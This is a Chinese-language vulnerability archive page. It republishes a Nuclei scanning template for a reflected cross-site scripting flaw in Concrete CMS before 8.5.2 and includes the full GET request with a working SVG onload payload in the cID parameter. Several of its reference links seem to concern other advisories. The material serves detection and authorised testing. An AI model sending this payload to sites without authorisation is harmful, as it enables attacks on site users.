---
title: 'concrete-xss: Concrete CMS <8.5.2 - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: concretecms
product: Concrete CMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/concrete/concrete-xss.yaml
biupoc_url: https://poc.biu.life/ti/u_Kfm_IUOHlHMdqoCq0_W_ryWLh5dTOSI4a53b2CiZsWtQcLujNxL3U3GBksS9zDIcaxnKzz5gihxP228xLGJQ6px-NiaaAjCQ
references:
- https://hackerone.com/reports/768313
- https://www.concretecms.org/about/project-news/security/2024-04-03-concrete-cms-new-cross-site-scripting-cves
- https://github.com/advisories/GHSA-4pcg-pjp5-3mc6
- https://sca.analysiscenter.veracode.com/vulnerability-database/security/concrete-cms-has-stored-cross-site/php/sid-160433
- https://www.edgescan.com/more-vulnerabilities-discovered-in-concrete5-by-edgescan-researcher/
- https://advisories.gitlab.com/composer/concrete5/concrete5/CVE-2025-8571/
- https://nvd.nist.gov/vuln/detail/CVE-2022-43695
- https://documentation.concretecms.org/developers/introduction/version-history/858-release-notes
- https://github.com/advisories/GHSA-36fr-3wg8-q5v8
---

# concrete-xss: Concrete CMS <8.5.2 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/u_Kfm_IUOHlHMdqoCq0_W_ryWLh5dTOSI4a53b2CiZsWtQcLujNxL3U3GBksS9zDIcaxnKzz5gihxP228xLGJQ6px-NiaaAjCQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Concrete CMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Concrete CMS before 8.5.2 contains a cross-site scripting vulnerability in preview_as_user function using cID parameter.

## PoC

```yaml
id: concrete-xss

info:
  name: Concrete CMS <8.5.2 - Cross-Site Scripting
  author: shifacyclewla,hackergautam,djoevanka
  severity: high
  description: Concrete CMS before 8.5.2 contains a cross-site scripting vulnerability in preview_as_user function using cID parameter.
  reference:
    - https://hackerone.com/reports/643442
    - https://github.com/concrete5/concrete5/pull/7999
    - https://twitter.com/JacksonHHax/status/1389222207805661187
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
  metadata:
    max-request: 1
  tags: hackerone,concrete,xss,cms,unauth,intrusive,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/ccm/system/panels/page/preview_as_user/preview?cID="></iframe><svg/onload=alert("{{randstr}}")>'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '</iframe><svg/onload=alert("{{randstr}}")>'

      - type: word
        part: header
        words:
          - "text/html"
          - "CONCRETE5"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a004730450220715b2cc187b4c5b531a1e6d558d5da347fa25b52afef4dc3f6195436ebee5fbd022100e2899eef18b2fcb378ed6475ddcc8f73128932e1f829726412182866ce9f1521:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_concrete-xss-concrete-cms-8-5-2-cross-site-scripting.yaml`](../../pocs/2025/2025_concrete-xss-concrete-cms-8-5-2-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/concrete/concrete-xss.yaml
- https://hackerone.com/reports/768313
- https://www.concretecms.org/about/project-news/security/2024-04-03-concrete-cms-new-cross-site-scripting-cves
- https://github.com/advisories/GHSA-4pcg-pjp5-3mc6
- https://sca.analysiscenter.veracode.com/vulnerability-database/security/concrete-cms-has-stored-cross-site/php/sid-160433
- https://www.edgescan.com/more-vulnerabilities-discovered-in-concrete5-by-edgescan-researcher/
- https://advisories.gitlab.com/composer/concrete5/concrete5/CVE-2025-8571/
- https://nvd.nist.gov/vuln/detail/CVE-2022-43695
- https://documentation.concretecms.org/developers/introduction/version-history/858-release-notes
- https://github.com/advisories/GHSA-36fr-3wg8-q5v8
